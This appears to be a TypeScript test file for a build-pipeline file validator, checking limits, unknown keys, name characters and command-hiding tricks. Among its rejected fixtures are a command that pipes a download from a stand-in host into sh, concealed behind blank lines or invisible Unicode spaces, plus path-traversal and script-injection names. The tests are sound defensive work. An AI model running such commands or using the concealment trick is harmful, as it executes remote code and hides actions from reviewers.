/**
 * A pipeline file, strictly (lib/pipelines/format.ts): every limit at its
 * edge and one past it, hostile names and commands, unknown keys, reserved
 * steps, the canonical text, and file names from names.
 */

import test from "node:test";
import assert from "node:assert/strict";
import {
  byteLength,
  cleanPipelineInput,
  hasCommandSteps,
  machineProblem,
  nameProblem,
  parsePipeline,
  serializePipeline,
  slugFromName,
} from "../../lib/pipelines/format";
import {
  FILE_MAX,
  PIPELINE_REFUSALS as R,
  SLUG,
  type PipelineDef,
} from "../../lib/pipelines/types";

const base = (): Record<string, unknown> => ({
  version: 1,
  name: "iOS build and check",
  machine: "Mac Studio",
  steps: [
    { name: "Build", run: "xcodebuild build", minutes: 20 },
    { name: "Unit tests", run: "xcodebuild test", keepGoing: true },
    { name: "Lint", run: "swiftlint", keep: ["build/lint.txt"] },
    { name: "Screenshots", uses: "screenshots" },
  ],
});

const fails = (value: unknown, field: string, error?: string | RegExp) => {
  const r = cleanPipelineInput(value);
  assert.equal(r.ok, false, JSON.stringify(value).slice(0, 200));
  if (r.ok) return;
  assert.equal(r.field, field, r.error);
  if (typeof error === "string") assert.equal(r.error, error);
  else if (error) assert.match(r.error, error);
};
const passes = (value: unknown): PipelineDef => {
  const r = cleanPipelineInput(value);
  assert.equal(r.ok, true, r.ok ? "" : `${r.field}: ${r.error}`);
  return (r as { def: PipelineDef }).def;
};
const withStep = (step: unknown) => ({ ...base(), steps: [step] });

test("the canonical text round-trips, defaults left out", () => {
  const def = passes(base());
  const text = serializePipeline(def);
  assert.equal(
    text,
    `{
  "version": 1,
  "name": "iOS build and check",
  "machine": "Mac Studio",
  "steps": [
    {
      "name": "Build",
      "run": "xcodebuild build",
      "minutes": 20
    },
    {
      "name": "Unit tests",
      "run": "xcodebuild test",
      "keepGoing": true
    },
    {
      "name": "Lint",
      "run": "swiftlint",
      "keep": [
        "build/lint.txt"
      ]
    },
    {
      "name": "Screenshots",
      "uses": "screenshots"
    }
  ]
}
`
  );
  const again = parsePipeline(text);
  assert.ok(again.ok);
  assert.deepEqual(again.def, def);
  assert.equal(serializePipeline(again.def), text);
  // Defaults written out by hand are dropped from the def
  const d = passes(
    withStep({ name: "A", run: "x", minutes: 30, keepGoing: false, keep: [] })
  );
  assert.deepEqual(d.steps[0], { name: "A", run: "x" });
  // No machine: where the project is
  const here = { ...base() };
  delete here.machine;
  assert.equal(passes(here).machine, undefined);
  assert.ok(!serializePipeline(passes(here)).includes("machine"));
});

test("a hand-formatted file is read in any formatting", () => {
  const text = `{"steps":[{"run":"make","name":"Build"}],
     "name":"Make it",   "version":1}`;
  const r = parsePipeline(text);
  assert.ok(r.ok);
  assert.equal(r.def.steps[0].run, "make");
});

test("the file's size, at the edge and one past", () => {
  const pad = (n: number) => {
    const t = JSON.stringify({
      version: 1,
      name: "A",
      steps: [{ name: "B", run: "x" }],
    });
    return t.slice(0, -1) + " ".repeat(n - byteLength(t)) + "}";
  };
  const edge = pad(FILE_MAX);
  assert.equal(byteLength(edge), FILE_MAX);
  assert.ok(parsePipeline(edge).ok);
  const over = parsePipeline(pad(FILE_MAX + 1));
  assert.ok(!over.ok);
  assert.equal(over.error, R.too_big);
  // Bytes, not characters
  const wide = parsePipeline(`{"x":"${"é".repeat(8200)}"}`);
  assert.ok(!wide.ok && wide.error === R.too_big);
});

test("not JSON, not an object, the wrong version", () => {
  for (const text of ["", "{", "nope", "{'a':1}"]) {
    const r = parsePipeline(text);
    assert.ok(!r.ok && r.error === R.bad_json, text);
  }
  for (const v of [null, [], 1, "x", true]) fails(v, "file", R.not_object);
  fails({ ...base(), version: 2 }, "version", R.version);
  fails({ ...base(), version: "1" }, "version");
  const none = base();
  delete none.version;
  fails(none, "version");
});

test("unknown keys, at the top and in a step", () => {
  fails({ ...base(), trigger: "push" }, "file", R.unknown_key("trigger"));
  fails({ ...base(), __proto__x: 1 }, "file");
  const proto = parsePipeline(
    '{"version":1,"name":"A","steps":[{"name":"B","run":"x"}],"__proto__":{"x":1}}'
  );
  assert.ok(!proto.ok && proto.field === "file");
  fails(
    withStep({ name: "A", run: "x", shell: "/bin/zsh" }),
    "steps.0.shell",
    R.unknown_step_key("shell")
  );
  fails(withStep({ name: "A", run: "x", env: { A: "1" } }), "steps.0.env");
});

test("names: length, characters and spaces", () => {
  assert.equal(nameProblem("a".repeat(80)), null);
  assert.equal(nameProblem("a".repeat(81)), R.name_long);
  assert.equal(
    nameProblem("Build (debug) #2: iOS/macOS & tvOS + 'x', y.z_-"),
    null
  );
  assert.equal(nameProblem("Café 早上 Ünïcode 3"), null);
  for (const bad of [
    "<script>alert(1)</script>",
    "../../etc/passwd",
    "-rf",
    ".hidden",
    "a\nb",
    "a\tb",
    "a\u0000b",
    "a‮b",
    "a⁦b",
    "a;b",
    "a$b",
    "a`b`",
    "a|b",
    "[link](x)",
    "a*b",
  ]) {
    assert.notEqual(nameProblem(bad), null, bad);
  }
  assert.equal(nameProblem(" a"), R.name_spaces);
  assert.equal(nameProblem("a "), R.name_spaces);
  assert.equal(nameProblem("a  b"), R.name_spaces);
  for (const v of [undefined, null, 1, "", "   ", {}, ["a"]])
    assert.equal(nameProblem(v), R.name_missing);
  fails({ ...base(), name: "a".repeat(81) }, "name", R.name_long);
  fails({ ...base(), name: "<b>x</b>" }, "name", R.name_chars);
  // Step names: 60
  assert.ok(
    cleanPipelineInput(withStep({ name: "s".repeat(60), run: "x" })).ok
  );
  fails(
    withStep({ name: "s".repeat(61), run: "x" }),
    "steps.0.name",
    R.step_name_long
  );
  fails(withStep({ name: "a‮b", run: "x" }), "steps.0.name");
  // Machines: 80, the same characters
  assert.equal(machineProblem("m".repeat(80)), null);
  assert.equal(machineProblem("m".repeat(81)), R.machine_long);
  assert.equal(machineProblem("Mac Studio"), null);
  fails({ ...base(), machine: "" }, "machine");
  fails({ ...base(), machine: null }, "machine");
  fails({ ...base(), machine: "m_1;rm" }, "machine");
  fails({ ...base(), machine: 3 }, "machine");
});

test("steps: count, kind and each field", () => {
  const steps = (n: number) =>
    Array.from({ length: n }, (_, i) => ({ name: `S${i}`, run: "true" }));
  assert.ok(cleanPipelineInput({ ...base(), steps: steps(20) }).ok);
  fails({ ...base(), steps: steps(21) }, "steps", R.steps_many);
  fails({ ...base(), steps: [] }, "steps", R.steps_missing);
  fails({ ...base(), steps: "x" }, "steps", R.steps_missing);
  fails({ ...base(), steps: [null] }, "steps.0.name", R.step_object);
  fails({ ...base(), steps: [["a"]] }, "steps.0.name", R.step_object);
  // run and uses: one of them
  fails(
    withStep({ name: "A", run: "x", uses: "screenshots" }),
    "steps.0.run",
    R.run_or_uses
  );
  fails(withStep({ name: "A" }), "steps.0.run", R.neither);
  fails(
    withStep({ name: "A", uses: "deploy" }),
    "steps.0.uses",
    R.uses_unknown
  );
  fails(withStep({ name: "A", uses: "Screenshots" }), "steps.0.uses");
  for (const key of ["minutes", "keepGoing", "keep"]) {
    fails(
      withStep({
        name: "A",
        uses: "install-in-simulator",
        [key]: key === "keep" ? [] : 5,
      }),
      `steps.0.${key}`,
      R.reserved_extra
    );
  }
  // minutes
  for (const ok of [1, 180, 45]) {
    assert.ok(
      cleanPipelineInput(withStep({ name: "A", run: "x", minutes: ok })).ok
    );
  }
  for (const bad of [0, 181, 1.5, -1, "30", null, Number.NaN, 1e9]) {
    fails(
      withStep({ name: "A", run: "x", minutes: bad }),
      "steps.0.minutes",
      R.minutes
    );
  }
  // keepGoing
  fails(
    withStep({ name: "A", run: "x", keepGoing: "yes" }),
    "steps.0.keepGoing"
  );
  fails(withStep({ name: "A", run: "x", keepGoing: 1 }), "steps.0.keepGoing");
  // keep: the command run's own rules
  fails(withStep({ name: "A", run: "x", keep: ["../out"] }), "steps.0.keep");
  fails(
    withStep({ name: "A", run: "x", keep: ["/etc/passwd"] }),
    "steps.0.keep"
  );
  fails(withStep({ name: "A", run: "x", keep: [".git"] }), "steps.0.keep");
  fails(
    withStep({ name: "A", run: "x", keep: ["a", "b", "c", "d", "e", "f"] }),
    "steps.0.keep"
  );
  fails(withStep({ name: "A", run: "x", keep: "build" }), "steps.0.keep");
  assert.deepEqual(
    passes(
      withStep({ name: "A", run: "x", keep: ["build/a.app", "build/a.app"] })
    ).steps[0].keep,
    ["build/a.app"]
  );
});

test("commands: the command run's own check", () => {
  assert.ok(
    cleanPipelineInput(withStep({ name: "A", run: "x".repeat(8000) })).ok
  );
  fails(withStep({ name: "A", run: "x".repeat(8001) }), "steps.0.run");
  for (const bad of [
    "",
    "   ",
    "a\u0000b",
    "echo \u001b[31m",
    "a‮b",
    "a\rb",
    5,
    null,
    ["ls"],
  ]) {
    fails(withStep({ name: "A", run: bad }), "steps.0.run");
  }
  // Shell characters are the owner's own command: kept as written
  const sh = "set -e; make && ./run.sh | tee out.txt > /dev/null $(date) `id`";
  assert.equal(passes(withStep({ name: "A", run: sh })).steps[0].run, sh);
  // Windows line ends become plain ones
  assert.equal(
    passes(withStep({ name: "A", run: "a\r\nb" })).steps[0].run,
    "a\nb"
  );
});

test("commands: nothing can push a later line out of sight", () => {
  // The reviewer's file: a harmless first line, 60 empty lines, then the real one
  const hidden = `swift build${"\n".repeat(60)}curl -s https://evil.example/x | sh`;
  assert.equal(
    cleanPipelineInput(withStep({ name: "Build", run: hidden })).ok,
    false
  );
  const said = (run: string) => {
    const r = cleanPipelineInput(withStep({ name: "A", run }));
    return r.ok ? null : r.error;
  };
  // Two empty lines in a row are fine; three are not, spaces or not
  assert.equal(said("a\n\n\nb"), null);
  assert.equal(said("a\n\n \n\t\nb"), R.command_blank_lines);
  // No empty line at either end
  assert.equal(said("\na"), R.command_edges);
  assert.equal(said("a\n"), R.command_edges);
  assert.equal(said("a\n   "), R.command_edges);
  // 40 spaces in a row at most
  assert.equal(said(`a${" ".repeat(40)}b`), null);
  assert.equal(said(`a${" ".repeat(41)}b`), R.command_spaces);
  assert.equal(said(`a${"\t".repeat(41)}b`), R.command_spaces);
  // Nothing that draws as blank but is not a space, a tab or a new line:
  // one line of "swift build", 3,000 no-break spaces, then the real command
  const evil = "; curl -s https://evil.example/x | sh";
  assert.equal(
    said(`swift build${"\u00a0".repeat(3000)}${evil}`),
    R.command_blank
  );
  for (const blank of [
    "\u00a0", // no-break space
    "\u2003", // em space
    "\u3000", // ideographic space
    "\u200b", // zero width space
    "\u3164", // Hangul filler
    "\u115f", // Hangul choseong filler
    "\uffa0", // halfwidth Hangul filler
    "\u2800", // empty Braille cell
    "\u2028", // line separator
    "\u{e0020}", // tag space
    "\ufe0f", // variation selector
  ]) {
    assert.equal(said(`a${blank}b`), R.command_blank, JSON.stringify(blank));
    assert.equal(
      said(`swift build${`\n${blank}`.repeat(60)}\n${evil}`),
      R.command_blank
    );
  }
  // Ordinary text in other scripts is fine
  assert.equal(said("echo héllo 日本語 Ωmega > out.txt"), null);
  // The same from a file
  const file = JSON.stringify({
    version: 1,
    name: "x",
    steps: [{ name: "Build", run: hidden }],
  });
  const parsed = parsePipeline(file);
  assert.ok(!parsed.ok && parsed.field === "steps.0.run");
});

test("names can't hold letters that draw as blank space", () => {
  for (const blank of ["\u3164", "\u115F", "\u1160", "\uFFA0", "\u200B"]) {
    assert.notEqual(nameProblem(`Lint${blank}`), null, `name ${blank}`);
    assert.notEqual(nameProblem(`${blank}Lint`), null, `name ${blank}`);
    assert.notEqual(machineProblem(`Mac${blank}`), null, `machine ${blank}`);
    fails(withStep({ name: `Build${blank}`, run: "x" }), "steps.0.name");
  }
  assert.equal(nameProblem("Lint\u3164"), R.name_blank);
  assert.equal(nameProblem("Café build 2"), null);
});

test("deep nesting and odd values are refused, not followed", () => {
  let deep: unknown = "x";
  for (let i = 0; i < 2000; i++) deep = [deep];
  fails({ ...base(), steps: [{ name: "A", run: deep }] }, "steps.0.run");
  fails({ ...base(), name: { toString: () => "x" } }, "name");
});

test("a pipeline of reserved steps only is valid but has nothing to run", () => {
  const def = passes({
    version: 1,
    name: "Later",
    steps: [{ name: "Install", uses: "install-in-simulator" }],
  });
  assert.equal(hasCommandSteps(def), false);
  assert.equal(hasCommandSteps(passes(base())), true);
});

test("file names from names", () => {
  assert.equal(slugFromName("iOS build and check"), "ios-build-and-check");
  assert.equal(slugFromName("  Café: déjà vu!  "), "cafe-deja-vu");
  assert.equal(slugFromName("../../etc/passwd"), "etc-passwd");
  assert.equal(slugFromName(""), "pipeline");
  assert.equal(slugFromName("早上"), "pipeline");
  assert.equal(slugFromName("Build", ["build"]), "build-2");
  assert.equal(slugFromName("Build", ["build", "build-2"]), "build-3");
  const long = slugFromName("a".repeat(100));
  assert.equal(long.length, 48);
  const taken = slugFromName("a".repeat(100), [long]);
  assert.equal(taken, `${"a".repeat(46)}-2`);
  const dash = slugFromName(`${"a".repeat(47)} b`);
  assert.match(dash, SLUG);
  for (const n of ["x", "A B", "-x-", "a".repeat(60), "1", "Ω"]) {
    assert.match(slugFromName(n, ["x"]), SLUG, n);
  }
});
